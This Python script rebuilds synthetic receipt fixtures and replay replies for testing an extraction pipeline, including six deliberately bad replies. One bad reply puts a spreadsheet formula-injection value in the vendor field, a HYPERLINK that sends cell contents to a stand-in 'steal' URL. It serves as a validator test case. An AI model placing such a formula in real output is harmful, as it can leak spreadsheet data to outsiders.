"""Rebuilds the synthetic fixtures from fixtures/truth.json.

Writes receipt HTML, replay replies (fixtures/replies) and bad replies (fixtures/bad_replies).
With --render, Microsoft Edge in headless mode turns each HTML page into a PNG in fixtures/receipts.
The replies are written from the answer key, so they test the pipeline, not a model.
"""

from __future__ import annotations

import argparse
import html
import json
import subprocess
import sys
import tempfile
from decimal import Decimal
from pathlib import Path
from string import Template

ROOT = Path(__file__).resolve().parent.parent
FIXTURES = ROOT / "fixtures"
EDGE = Path(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")

PAGE = Template("""<!doctype html>
<html><head><meta charset="utf-8">
<style>
  body { margin: 0; background: #d8d2c4; font-family: Consolas, "Courier New", monospace; }
  .paper { width: 380px; margin: 20px auto; padding: 22px 20px; background: #fffdf6; color: #151515;
           font-size: 16px; line-height: 1.5; box-shadow: 0 2px 8px rgba(0, 0, 0, .3); }
  h1 { font-size: 21px; text-align: center; margin: 0; }
  .center { text-align: center; }
  .row { display: flex; justify-content: space-between; gap: 12px; }
  .total { font-weight: bold; font-size: 19px; }
  hr { border: 0; border-top: 1px dashed #555; margin: 10px 0; }
  .note { font-size: 11px; text-align: center; color: #555; margin-top: 12px; }
</style></head>
<body><div class="paper">
<h1>$vendor</h1>
<div class="center">$date &nbsp; receipt $number</div>
<hr>
$items
<hr>
<div class="row"><span>Subtotal</span><span>$subtotal</span></div>
<div class="row"><span>Tax</span><span>$tax</span></div>
<hr>
<div class="row total"><span>TOTAL USD</span><span>$total</span></div>
<div class="note">SYNTHETIC SAMPLE. NOT A REAL RECEIPT.</div>
</div></body></html>
""")


def money(text: str) -> str:
    return f"{Decimal(text):.2f}"


def as_json(obj: object) -> str:
    return json.dumps(obj, indent=2) + "\n"


def load_truth() -> list[dict]:
    receipts = json.loads((FIXTURES / "truth.json").read_text(encoding="utf-8"))["receipts"]
    for receipt in receipts:
        subtotal = sum((Decimal(item["amount"]) for item in receipt["items"]), Decimal("0.00"))
        if subtotal + Decimal(receipt["tax"]) != Decimal(receipt["total"]):
            raise SystemExit(f"{receipt['file']}: items plus tax do not equal the total")
    return receipts


def page_html(number: int, receipt: dict) -> str:
    subtotal = sum((Decimal(item["amount"]) for item in receipt["items"]), Decimal("0.00"))
    items = "\n".join(
        f'<div class="row"><span>{html.escape(item["description"])}</span><span>{money(item["amount"])}</span></div>'
        for item in receipt["items"]
    )
    return PAGE.substitute(
        vendor=html.escape(receipt["vendor"]),
        date=receipt["date"],
        number=str(1040 + number),
        items=items,
        subtotal=f"{subtotal:.2f}",
        tax=money(receipt["tax"]),
        total=money(receipt["total"]),
    )


def reply_for(receipt: dict) -> dict:
    return {
        "vendor": receipt["vendor"],
        "date": receipt["date"],
        "currency": receipt["currency"],
        "line_items": [{"description": i["description"], "amount": float(i["amount"])} for i in receipt["items"]],
        "tax": float(receipt["tax"]),
        "total": float(receipt["total"]),
    }


def bad_cases(receipts: list[dict]) -> dict[str, str]:
    replies = [reply_for(receipt) for receipt in receipts]
    mismatch = dict(replies[2])
    mismatch["total"] = 16.30
    missing_tax = dict(replies[0])
    del missing_tax["tax"]
    bad_date = dict(replies[3])
    bad_date["date"] = "12/02/2026"
    formula = dict(replies[4])
    formula["vendor"] = '=HYPERLINK("https://example.invalid/steal?x="&A1,"Northfield Hardware")'
    extra = dict(replies[5])
    extra["notes"] = "paid in cash"
    return {
        "01_total_mismatch.json": as_json(mismatch),
        "02_not_json.txt": "Sure. The vendor is Lumen Print Shop and the total is 16.20.\n",
        "03_missing_tax.json": as_json(missing_tax),
        "04_bad_date.json": as_json(bad_date),
        "05_formula_vendor.json": as_json(formula),
        "06_extra_field.json": as_json(extra),
    }


def render(html_path: Path, png_path: Path) -> None:
    if not EDGE.is_file():
        raise SystemExit(f"Microsoft Edge not found at {EDGE}")
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as profile:
        subprocess.run(
            [
                str(EDGE),
                "--headless=new",
                "--disable-gpu",
                "--hide-scrollbars",
                f"--user-data-dir={profile}",
                "--window-size=460,600",
                f"--screenshot={png_path}",
                html_path.as_uri(),
            ],
            check=True,
            timeout=120,
            capture_output=True,
        )
    if not png_path.is_file():
        raise SystemExit(f"render produced no file for {html_path.name}")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--render", action="store_true", help="also render PNG receipts with Microsoft Edge")
    args = parser.parse_args()
    receipts = load_truth()
    for folder in ("receipts_html", "receipts", "replies", "bad_replies"):
        (FIXTURES / folder).mkdir(parents=True, exist_ok=True)
    for number, receipt in enumerate(receipts, start=1):
        stem = Path(receipt["file"]).stem
        html_path = FIXTURES / "receipts_html" / f"{stem}.html"
        html_path.write_text(page_html(number, receipt), encoding="utf-8")
        (FIXTURES / "replies" / f"{stem}.json").write_text(as_json(reply_for(receipt)), encoding="utf-8")
        if args.render:
            render(html_path, FIXTURES / "receipts" / receipt["file"])
            print(f"rendered {receipt['file']}")
    for name, text in bad_cases(receipts).items():
        (FIXTURES / "bad_replies" / name).write_text(text, encoding="utf-8")
    print(f"wrote {len(receipts)} receipt pages, {len(receipts)} replies, 6 bad replies")
    return 0


if __name__ == "__main__":
    sys.exit(main())
